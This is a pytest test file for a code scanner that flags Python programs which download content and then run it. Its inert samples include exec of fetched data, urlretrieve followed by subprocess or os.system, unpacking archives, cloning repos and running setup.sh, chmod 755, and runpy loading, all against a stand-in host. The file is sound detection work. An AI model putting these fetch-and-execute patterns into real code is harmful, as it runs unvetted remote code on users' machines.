"""Where a Python file runs what it downloads (`detect/code/download_flow.py`): how a downloaded value, a file written from it, a copy, an
unpacked folder or a checkout reaches something that runs, and when a downloaded value leaves the file. Every program is inert text; hosts
do not exist. Each case gives the source and the lines on which it runs a download."""

from __future__ import annotations

import pytest

from cordon_scanner.detect.code.download_flow import PythonDownloads


class Lines:
    @staticmethod
    def source(*lines: str) -> str:
        return "\n".join(lines) + "\n"


FETCH = 'data = urllib.request.urlopen("http://a.invalid/x").read()'
IMPORTS = "import os, shutil, stat, subprocess, urllib.request, tarfile\nfrom pathlib import Path"


class TestWhatRunsADownload:
    @pytest.mark.parametrize(
        ("text", "runs"),
        [
            # a downloaded value handed to a dynamic run
            (Lines.source(IMPORTS, FETCH, "exec(data)"), [4]),
            (Lines.source(IMPORTS, FETCH, "eval(data)"), [4]),
            (Lines.source(IMPORTS, FETCH, "exec(compile(data, 'x', 'exec'))"), [4]),
            (Lines.source(IMPORTS, "exec('print(1)')"), []),
            # a value that is parsed or printed is data
            (Lines.source(IMPORTS, FETCH, "print(len(data))"), []),
            # a file written by urlretrieve, then run
            (
                Lines.source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/x", "/tmp/x")',
                    'subprocess.run(["/tmp/x"])',
                ),
                [4],
            ),
            (
                Lines.source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/x", "/tmp/x")',
                    'os.system("sh /tmp/x")',
                ),
                [4],
            ),
            (
                Lines.source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/x", "/tmp/x")',
                    'os.system("echo hi")',
                ),
                [],
            ),
            # a file written through a handle
            (
                Lines.source(
                    IMPORTS,
                    FETCH,
                    'with open("/tmp/x", "wb") as f:',
                    "    f.write(data)",
                    'subprocess.run(["/tmp/x"])',
                ),
                [6],
            ),
            (
                Lines.source(
                    IMPORTS,
                    FETCH,
                    'f = open("/tmp/x", "wb")',
                    "f.write(data)",
                    'subprocess.run(["/tmp/x"])',
                ),
                [6],
            ),
            (
                Lines.source(
                    IMPORTS,
                    FETCH,
                    'f = open("/tmp/x", mode="ab")',
                    "f.writelines([data])",
                    'subprocess.run(["/tmp/x"])',
                ),
                [6],
            ),
            (
                Lines.source(
                    IMPORTS,
                    FETCH,
                    'f = open("/tmp/x", "rb")',
                    "f.write(data)",
                    'subprocess.run(["/tmp/x"])',
                ),
                [],
            ),
            (
                Lines.source(
                    IMPORTS,
                    FETCH,
                    'f = open("/tmp/x", "wb")',
                    "f.write(b'other')",
                    'subprocess.run(["/tmp/x"])',
                ),
                [],
            ),
            (
                Lines.source(
                    IMPORTS,
                    'r = urllib.request.urlopen("http://a.invalid/x")',
                    'with open("/tmp/x", "wb") as f:',
                    "    shutil.copyfileobj(r, f)",
                    'subprocess.run(["/tmp/x"])',
                ),
                [6],
            ),
            # a path written by pathlib
            (
                Lines.source(
                    IMPORTS, FETCH, 'Path("/tmp/x").write_bytes(data)', 'subprocess.run(["/tmp/x"])'
                ),
                [5],
            ),
            (
                Lines.source(
                    IMPORTS,
                    FETCH,
                    'p = Path("/tmp/x")',
                    "p.write_text(data)",
                    'os.system("/tmp/x --go")',
                ),
                [6],
            ),
            (
                Lines.source(
                    IMPORTS,
                    FETCH,
                    'Path("/tmp/x").write_text("fixed")',
                    'subprocess.run(["/tmp/x"])',
                ),
                [],
            ),
            # a copy or a move carries it
            (
                Lines.source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/x", "/tmp/x")',
                    'shutil.copy("/tmp/x", "/tmp/y")',
                    'subprocess.run(["/tmp/y"])',
                ),
                [5],
            ),
            (
                Lines.source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/x", "/tmp/x")',
                    'shutil.move("/tmp/x", "/tmp/y")',
                    'subprocess.run(["/tmp/y"])',
                ),
                [5],
            ),
            (
                Lines.source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/x", "/tmp/x")',
                    'shutil.copy("/tmp/other", "/tmp/y")',
                    'subprocess.run(["/tmp/y"])',
                ),
                [],
            ),
            # an unpacked folder
            (
                Lines.source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/a.zip", "/tmp/a.zip")',
                    'shutil.unpack_archive("/tmp/a.zip", "/tmp/d")',
                    'subprocess.run(["/tmp/d/run"])',
                ),
                [5],
            ),
            (
                Lines.source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/a.zip", "/tmp/a.zip")',
                    'shutil.unpack_archive("/tmp/a.zip", extract_dir="/tmp/d")',
                    'subprocess.run(["/tmp/d/run"])',
                ),
                [5],
            ),
            (
                Lines.source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/a.zip", "/tmp/a.zip")',
                    'shutil.unpack_archive("/tmp/a.zip")',
                    'subprocess.run(["./run"])',
                ),
                [5],
            ),
            (
                Lines.source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/a.tgz", "/tmp/a.tgz")',
                    'tar = tarfile.open("/tmp/a.tgz")',
                    'tar.extractall(path="/tmp/d")',
                    'subprocess.run(["/tmp/d/run"])',
                ),
                [6],
            ),
            # a checkout
            (
                Lines.source(
                    IMPORTS,
                    "import git",
                    'git.Repo.clone_from("http://a.invalid/r.git", "/tmp/r")',
                    'subprocess.run(["/tmp/r/setup.sh"])',
                ),
                [5],
            ),
            (
                Lines.source(
                    IMPORTS,
                    'subprocess.run(["git", "clone", "http://a.invalid/r.git", "/tmp/r"])',
                    'subprocess.run(["/tmp/r/setup.sh"])',
                ),
                [4],
            ),
            (
                Lines.source(
                    IMPORTS,
                    'subprocess.run(["git", "clone", "--depth", "1", "http://a.invalid/r.git", "/tmp/r"])',
                    'subprocess.run(["/tmp/r/setup.sh"])',
                ),
                [4],
            ),
            (
                Lines.source(
                    IMPORTS,
                    'subprocess.run(["git", "clone", "http://a.invalid/r.git"])',
                    'subprocess.run(["r/setup.sh"])',
                ),
                [4],
            ),
            (
                Lines.source(
                    IMPORTS, 'subprocess.run(["git", "clone"])', 'subprocess.run(["r/setup.sh"])'
                ),
                [],
            ),
            (
                Lines.source(
                    IMPORTS, 'subprocess.run(["git", "status"])', 'subprocess.run(["r/setup.sh"])'
                ),
                [],
            ),
            # run from inside a checkout
            (
                Lines.source(
                    IMPORTS,
                    'git.Repo.clone_from("http://a.invalid/r.git", "/tmp/r")',
                    'os.chdir("/tmp/r")',
                    'subprocess.run(["sh", "setup.sh"])',
                ),
                [5],
            ),
            (
                Lines.source(
                    IMPORTS,
                    'git.Repo.clone_from("http://a.invalid/r.git", "/tmp/r")',
                    'os.chdir("/tmp/other")',
                    'subprocess.run(["sh", "setup.sh"])',
                ),
                [],
            ),
            (
                Lines.source(
                    IMPORTS,
                    'git.Repo.clone_from("http://a.invalid/r.git", "/tmp/r")',
                    'os.chdir("/tmp/r")',
                    'subprocess.run(["sh", "-c", "true"])',
                ),
                [],
            ),
            # making a download executable has one purpose
            (
                Lines.source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/x", "/tmp/x")',
                    'os.chmod("/tmp/x", 0o755)',
                ),
                [4],
            ),
            (
                Lines.source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/x", "/tmp/x")',
                    'os.chmod("/tmp/x", 0o644)',
                ),
                [],
            ),
            (
                Lines.source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/x", "/tmp/x")',
                    'os.chmod("/tmp/x", stat.S_IRWXU)',
                ),
                [4],
            ),
            (
                Lines.source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/x", "/tmp/x")',
                    'os.chmod("/tmp/other", 0o755)',
                ),
                [],
            ),
            # a runner named bare is not read as a process runner
            (Lines.source("from subprocess import run", 'run(["/tmp/x"])'), []),
        ],
    )
    def test_each_shape(self, text: str, runs: list[int]) -> None:
        assert PythonDownloads.runs(text) == runs

    def test_a_file_that_does_not_parse_has_no_answer(self) -> None:
        assert PythonDownloads.runs("def (:\n") is None


class TestWhatLetsADownloadLeave:
    @pytest.mark.parametrize(
        ("text", "stays"),
        [
            # only printed, measured or logged
            (Lines.source(IMPORTS, "def f():", f"    {FETCH}", "    print(len(data))"), True),
            (Lines.source(IMPORTS, "def f():", f"    {FETCH}", "    n = len(data)"), True),
            # returned, yielded, kept on an object, a subscript or a module name
            (Lines.source(IMPORTS, "def f():", f"    {FETCH}", "    return data"), False),
            (Lines.source(IMPORTS, "def f():", f"    {FETCH}", "    yield data"), False),
            (Lines.source(IMPORTS, "def f():", f"    {FETCH}", "    yield from [data]"), False),
            (Lines.source(IMPORTS, "class C: pass", "c = C()", FETCH, "c.body = data"), False),
            (Lines.source(IMPORTS, "cache = {}", FETCH, "cache['k'] = data"), False),
            (Lines.source(IMPORTS, FETCH), False),
            (
                Lines.source(
                    IMPORTS, "def f():", f"    {FETCH}", "    local = data", "    print(local)"
                ),
                True,
            ),
            (
                Lines.source(
                    IMPORTS, "def f():", "    global kept", f"    {FETCH}", "    kept = data"
                ),
                False,
            ),
            (
                Lines.source(
                    IMPORTS, "value: bytes = urllib.request.urlopen('http://a.invalid/x').read()"
                ),
                False,
            ),
            # written to a path, or handed to a call the flow does not resolve
            (
                Lines.source(IMPORTS, 'urllib.request.urlretrieve("http://a.invalid/x", "/tmp/x")'),
                False,
            ),
            (Lines.source(IMPORTS, "def f():", f"    {FETCH}", "    unknown_call(data)"), False),
            (
                Lines.source(IMPORTS, "def f():", f"    {FETCH}", "    unknown_call(body=data)"),
                False,
            ),
            (Lines.source(IMPORTS, "def f():", f"    {FETCH}", "    print(data)"), True),
            (
                Lines.source(
                    IMPORTS,
                    "def f():",
                    f"    {FETCH}",
                    "    json.loads(data)",
                    "    json.dumps(data)",
                ),
                True,
            ),
            (Lines.source(IMPORTS, "def f():", f"    {FETCH}", "    return lambda: data"), False),
            (Lines.source(IMPORTS, "def f():", f"    {FETCH}", "    g = lambda: data"), False),
            # run: reported by the run, not as a leak
            (Lines.source(IMPORTS, "def f():", f"    {FETCH}", "    exec(data)"), False),
            # a download that parses to nothing
            ("def (:\n", False),
        ],
    )
    def test_each_shape(self, text: str, stays: bool) -> None:
        assert PythonDownloads.nothing_reaches_a_sink(text) is stays


class TestTheRestOfThePythonShapes:
    DOWNLOAD = 'urllib.request.urlretrieve("http://a.invalid/x.py", "/tmp/x.py")'

    @pytest.mark.parametrize(
        ("text", "runs"),
        [
            # a path kept in a name
            (
                Lines.source(
                    IMPORTS,
                    'X = "/tmp/x"',
                    'urllib.request.urlretrieve("http://a.invalid/x", X)',
                    "subprocess.run([X])",
                ),
                [5],
            ),
            # a loop over a download
            (
                Lines.source(
                    IMPORTS,
                    'for chunk in urllib.request.urlopen("http://a.invalid/x"):',
                    "    exec(chunk)",
                ),
                [4],
            ),
            # an open with no path, a write to a handle never opened here, a with that names no handle
            (
                Lines.source(
                    IMPORTS, FETCH, "f = open()", "f.write(data)", 'subprocess.run(["/tmp/x"])'
                ),
                [],
            ),
            (
                Lines.source(
                    IMPORTS,
                    'r = urllib.request.urlopen("http://a.invalid/x")',
                    "shutil.copyfileobj(r, g)",
                    'subprocess.run(["/tmp/x"])',
                ),
                [],
            ),
            (
                Lines.source(
                    IMPORTS,
                    FETCH,
                    'with open("/tmp/x", "wb"):',
                    "    pass",
                    'subprocess.run(["/tmp/x"])',
                ),
                [],
            ),
            # a module loaded from a downloaded file
            (Lines.source(IMPORTS, "import runpy", DOWNLOAD, 'runpy.run_module("x")'), [5]),
            (Lines.source(IMPORTS, "import runpy", DOWNLOAD, 'runpy.run_module("other")'), []),
            (Lines.source(IMPORTS, "import runpy", DOWNLOAD, 'runpy.run_path("/tmp/x.py")'), [5]),
            (
                Lines.source(
                    IMPORTS,
                    "import importlib.util",
                    DOWNLOAD,
                    'spec = importlib.util.spec_from_file_location("x", "/tmp/x.py")',
                    "m = importlib.util.module_from_spec(spec)",
                    "spec.loader.exec_module(m)",
                ),
                [7],
            ),
            (
                Lines.source(
                    IMPORTS,
                    DOWNLOAD,
                    "loader = SourceFileLoader('x', '/tmp/x.py')",
                    "loader.load_module()",
                ),
                [5],
            ),
            (Lines.source(IMPORTS, "for x in [1, 2]:", "    exec('pass')"), []),
            (
                Lines.source(
                    IMPORTS,
                    'subprocess.run(["git", "clone", "--help"])',
                    'subprocess.run(["r/setup.sh"])',
                ),
                [],
            ),
            # a call that is not a name or an attribute
            (Lines.source(IMPORTS, FETCH, "handlers['a']()()", "print(1)"), []),
        ],
    )
    def test_each_shape(self, text: str, runs: list[int]) -> None:
        assert PythonDownloads.runs(text) == runs

    def test_a_bare_return_leaves_nothing(self) -> None:
        assert (
            PythonDownloads.nothing_reaches_a_sink(Lines.source("def f():", "    return")) is True
        )
